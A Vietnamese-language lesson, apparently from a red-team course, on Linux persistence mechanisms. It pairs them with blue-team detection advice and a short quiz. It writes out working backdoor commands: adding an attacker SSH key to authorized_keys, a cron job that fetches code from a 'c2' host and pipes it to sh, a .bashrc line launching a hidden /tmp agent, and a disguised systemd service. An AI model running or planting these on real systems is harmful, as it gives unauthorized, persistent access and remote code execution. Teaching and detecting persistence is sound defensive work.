# 1. Persistence trên Linux

<div class="muc-tieu">

**Sau bài này bạn sẽ:** biết các cơ chế persistence phổ biến trên Linux và — quan trọng hơn — nơi blue team tìm chúng.

</div>

::: danger Chỉ khi được ủy quyền, và luôn gỡ sạch
Ghi lại mọi cơ chế bạn cài để dọn sau engagement.
:::

## Nguyên lý: gắn vào sự kiện lặp lại

Mỗi cơ chế dưới đây gắn việc chạy mã của bạn vào một sự kiện: khởi động, đăng nhập, theo lịch, hay mở shell.

## Các cơ chế phổ biến

### SSH authorized_keys (kín đáo, bền)

Thêm khóa công khai của bạn vào `~/.ssh/authorized_keys` của một user → đăng nhập SSH bất cứ lúc nào bằng khóa riêng, *không cần mật khẩu* (vẫn hợp lệ kể cả khi user đổi mật khẩu).

```bash
echo 'ssh-ed25519 AAAA... ke_cua_ban' >> /home/user/.ssh/authorized_keys
```

### Cron / systemd timer (theo lịch)

```bash
# crontab người dùng hoặc /etc/cron.d/
(crontab -l 2>/dev/null; echo '*/10 * * * * /usr/bin/curl -s http://c2/x | sh') | crontab -
# systemd timer: tạo .service + .timer trong /etc/systemd/system/ hoặc ~/.config/systemd/user/
```

### File cấu hình shell (khi mở terminal)

```bash
# .bashrc / .bash_profile / .profile — chạy khi user mở shell
echo '/usr/bin/nohup /tmp/.agent >/dev/null 2>&1 &' >> ~/.bashrc
```

### Startup service / systemd unit

```bash
# tạo một systemd service tự khởi động cùng máy
# /etc/systemd/system/updater.service → ExecStart=/path/payload ; systemctl enable updater
```

### Các cơ chế kín hơn (để nhận diện)

- **Udev rule**: chạy mã khi một thiết bị xuất hiện.
- **MOTD / PAM**: chạy khi đăng nhập.
- **SUID backdoor**: để lại một binary SUID để lấy lại root (xem [leo quyền Linux](/linux-privesc/suid)).
- **Thêm user root**: thêm một user có `uid=0` (rất ồn, dễ bị bắt).

## Ví dụ: vì sao authorized_keys là persistence ưa thích

Nó *trông hợp lệ* (SSH key là cơ chế đăng nhập bình thường), bền (qua reboot, qua đổi mật khẩu), và kín (không có tiến trình lạ chạy nền). Đó là lý do nó phổ biến — và cũng là lý do blue team phải *giám sát thay đổi* file `authorized_keys`.

## Dấu vết & phát hiện (cho blue team)

- **Giám sát toàn vẹn** (AIDE/auditd) trên: `~/.ssh/authorized_keys`, `.bashrc`/`.profile`, `/etc/cron*`, `/etc/systemd/system/`, `/etc/passwd`.
- `auditd` theo dõi ghi vào các file/thư mục nhạy cảm trên.
- Săn **user lạ có uid=0** (`awk -F: '$3==0' /etc/passwd`), cron job lạ, systemd unit mới.
- So baseline: hệ thống *bình thường* có gì; cái mới xuất hiện là đáng ngờ.

## Tự kiểm tra

<div class="mcq">
<p class="mcq-q">1. Nguyên lý chung của mọi kỹ thuật persistence là gì?</p>
<ul class="mcq-opts">
<li>Mã hóa ổ đĩa</li>
<li data-correct="true">Gắn việc thực thi mã vào một sự kiện sẽ lặp lại (khởi động, đăng nhập, theo lịch...)</li>
<li>Xóa log</li>
<li>Tắt mạng</li>
</ul>
<div class="mcq-exp">

cron (theo lịch), .bashrc (mở shell), systemd (khởi động), authorized_keys (đăng nhập) — tất cả đều bám vào một sự kiện lặp lại.

</div>
</div>

<div class="mcq">
<p class="mcq-q">2. Vì sao <code>authorized_keys</code> là persistence ưa thích?</p>
<ul class="mcq-opts">
<li>Vì nó cần quyền root</li>
<li data-correct="true">Trông hợp lệ, bền qua reboot và đổi mật khẩu, không có tiến trình lạ chạy nền</li>
<li>Vì nó mã hóa mạnh</li>
<li>Vì nó nhanh hơn cron</li>
</ul>
<div class="mcq-exp">

SSH key là cơ chế đăng nhập bình thường nên kín; blue team phải giám sát *thay đổi* file này.

</div>
</div>

<div class="mcq">
<p class="mcq-q">3. Blue team nên giám sát toàn vẹn những file/thư mục nào?</p>
<ul class="mcq-opts">
<li>Chỉ /tmp</li>
<li>Chỉ /var/log</li>
<li data-correct="true">authorized_keys, .bashrc/.profile, /etc/cron*, /etc/systemd/system/, /etc/passwd</li>
<li>Không cần giám sát gì</li>
</ul>
<div class="mcq-exp">

Đây là các điểm bám persistence phổ biến; AIDE/auditd + so baseline giúp phát hiện cơ chế mới cài.

</div>
</div>

→ Tiếp theo: [2. Persistence trên Windows](/persistence/windows)
